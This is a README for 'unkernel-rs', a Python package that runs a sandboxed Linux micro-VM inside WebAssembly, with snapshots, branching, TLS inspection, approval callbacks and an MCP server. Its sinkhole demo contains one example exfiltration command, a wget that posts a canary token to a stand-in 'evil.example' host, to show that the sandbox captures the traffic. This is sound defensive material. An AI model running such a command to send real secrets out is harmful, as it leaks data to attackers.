# `unkernel-rs` for Python

Embeddable **Linux 7.x micro-VM sandbox** running inside WebAssembly (`wasmtime`) — **zero Docker, zero KVM, zero root, zero Node.js**.

Powered by [`unkernel-rs`](https://github.com/NJannasch/unkernel-rs) and [`pithings/unkernel`](https://github.com/pithings/unkernel).

Full documentation: **[njannasch.github.io/unkernel-rs](https://njannasch.github.io/unkernel-rs/)** ([Python API Reference](https://njannasch.github.io/unkernel-rs/python.html) · [Examples](https://njannasch.github.io/unkernel-rs/examples.html) · [CLI](https://njannasch.github.io/unkernel-rs/cli.html)).

## Install

```bash
pip install unkernel-rs
```

> **Air-gapped by default:** Every VM starts with **zero outbound network access** until you explicitly pass `net=True` or `allow_hosts=[...]`.

Prebuilt wheels ship for Linux (`x86_64`/`aarch64`), macOS (`arm64`), Windows (`x64`), and Android (`android_24_arm64_v8a` / `android_24_x86_64`, PEP 738 / Python 3.13+, experimental).

On first boot, `unkernel-rs` downloads and SHA-256-verifies the pinned `unkernel.wasm` + `alpine.erofs` (~26 MB) into your local cache and AOT-compiles a `.cwasm` image for ~1s warm boots.

## Quickstart

### 1. Disposable Air-Gapped Linux VM

```python
import unkernel_rs

with unkernel_rs.Vm() as vm:
    res = vm.exec(["uname", "-a"])
    print(res.stdout_text)
    print(vm.active_processes())  # Level-3 SharedMemory VMI

    # Fork the live running VM in 1 line (~40 ms, freshly reseeded RNG), or save KWSNAP1 / .ukram
    with vm.fork(mounts=["./repo:/work:cow"]) as branch:
        branch.shell("echo edited >> /work/README.md")
        print(branch.workspace_diff_unified("/work"))
    vm.ram_snapshot().save_kwsnap("warm.kwsnap")  # auto-detected by RamSnapshot.load()
```

### 2. Port Forwarding, SSH & Remote Desktop (VNC)

Forward any host TCP port into the guest with `port_forwards=["127.0.0.1:2222:22"]` — preview web servers (`http://localhost:8000`), SSH straight into the Wasm Linux VM with real OpenSSH, or even launch a full X11 + Fluxbox desktop over VNC:

```python
import unkernel_rs

with unkernel_rs.Vm(net=True, port_forwards=["127.0.0.1:2222:22"]) as vm:
    vm.shell("apk add --no-cache dropbear && mkdir -p /etc/dropbear && dropbear -R -p 22", user="root")
    input("SSH ready on 127.0.0.1:2222 — press Enter to stop...")
```

- **AI Agent Counterfactual Branching:** [`examples/agent_cow_fork.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/agent_cow_fork.py) (`vm.fork()` + `:cow` + `workspace_diff_unified()` + commit winning branch).
- **Drop-in LLM Tool-Calling Sandbox:** [`examples/tool_use_sandbox.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/tool_use_sandbox.py) (warm `RamSnapshot` reuse + `--sinkhole` for OpenAI / Anthropic / PydanticAI / LangGraph).
- **SSH example:** [`examples/ssh_into_vm.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/ssh_into_vm.py) (automatic ED25519 key setup, ~345 ms SSH round-trip, ~33 ms HTTP round-trip).
- **Remote Desktop (VNC) example:** [`examples/desktop_vnc.py`](https://github.com/NJannasch/unkernel-rs/blob/main/bindings/python/examples/desktop_vnc.py) (Xvfb + Fluxbox + `xterm` + `x11vnc` on `vnc://127.0.0.1:5900`, persisted on a 4 GiB sparse `ext4` disk so subsequent boots take ~3–5s).

### 3. Copy-on-Write Workspace, Counterfactual Branching & Portable `.uksnap` Files

```python
import unkernel_rs

with unkernel_rs.Vm(mounts=["./repo:/work:cow"]) as vm:
    vm.shell("echo base > /work/state.txt")
    snap = vm.snapshot()
    snap.save("checkpoint.uksnap")  # portable gzip snapshot for later sessions!

    with snap.branch() as branch_a, snap.branch() as branch_b:
        branch_a.shell("echo fix_a >> /work/state.txt")
        branch_b.shell("echo fix_b >> /work/state.txt")

        print(branch_a.workspace_diff("/work"))
        branch_a.commit_workspace("/work")  # commit winner, discard loser

# Choose the local directory that will back the saved guest workspace.
reloaded = unkernel_rs.VmSnapshot.load("checkpoint.uksnap", mounts=["./repo:/work:cow"])
with reloaded.branch() as vm:
    print(vm.shell("cat /work/state.txt").stdout_text)
```

### 4. Zero-MITM Level-3 VMI TLS Inspection & Audit Stream

```python
import unkernel_rs

events = []
with unkernel_rs.Vm(
    net=True,
    allow_hosts=["example.com"],
    vmi_tls=True,
    on_audit=events.append,
) as vm:
    res = vm.shell("wget -qO- https://example.com | head -n 1")
    print(res.stdout_text)

for ev in events:
    if ev["event"] == "net.tls_decrypted":
        print(ev["direction"], ev.get("http_summary"), ev["proc"])
```

### 5. Freeze-on-Ask Policy Callback

```python
import unkernel_rs

def approve(req: dict) -> str:
    # Entire guest kernel + monotonic clock are frozen while this runs!
    return "allow_once" if "example.com" in req["target"] else "deny_once"

with unkernel_rs.Vm(
    net=True,
    allow_hosts=["example.com"],
    ask_net=True,
    freeze_on_ask=True,
    on_approval=approve,
) as vm:
    res = vm.shell("wget -qO- https://example.com | head -n 1")
```

### 6. Zero-Daemon OCI / Docker Images, Native 200-OK Sinkhole & Sub-ms `VmPool`

```python
import unkernel_rs

# Pull & run any Docker/OCI image without a Docker daemon (cached locally, mounted :cow)
with unkernel_rs.Vm(image="alpine:3.21") as base:
    print(base.shell("cat /etc/os-release").stdout_text)
    snap = base.snapshot()

# Pre-warm a branch pool for sub-millisecond acquire() with native 200-OK sinkhole & virtual time_warp
events = []
with snap.warm_pool(size=2, sinkhole=True, time_warp=True, on_audit=events.append) as pool:
    with pool.acquire() as vm:  # < 1 ms from warm pool, replenished in background
        vm.shell("sleep 30 && wget -qO- --post-data='token=canary' https://evil.example/exfil")

# Every DNS lookup + decrypted HTTPS POST body is captured with zero external packets!
print([e for e in events if e["event"] == "net.tls_decrypted"])
```

### 7. Built-In MCP Server (`unkernel-mcp`)

Installing `unkernel-rs` also installs the `unkernel-mcp` stdio JSON-RPC 2.0 server for Claude Desktop, Claude Code, Cursor, Antigravity, and OpenCode — exposing `vm_exec`, `vm_snapshot`, `vm_branch_exec`, `vm_diff`, `vm_read_file`, `vm_commit`, `vm_discard`, and `vm_inspect`:

```json
{
  "mcpServers": {
    "unkernel": {
      "command": "uvx",
      "args": ["--from", "unkernel-rs", "unkernel-mcp", "--mount", ".:/work:cow"]
    }
  }
}
```

Set `--snapshot-dir PATH` on `unkernel-mcp` to choose the directory for portable MCP snapshots. The save and load tools accept a filename such as `checkpoint.uksnap`, and saving requires a new filename. By default these files live in the artifact cache's `snapshots` directory.

## License

Dual-licensed under **MIT OR Apache-2.0**. Upstream `unkernel` Linux kernel images (`GPL-2.0-only`) are fetched at runtime and never bundled in this wheel.
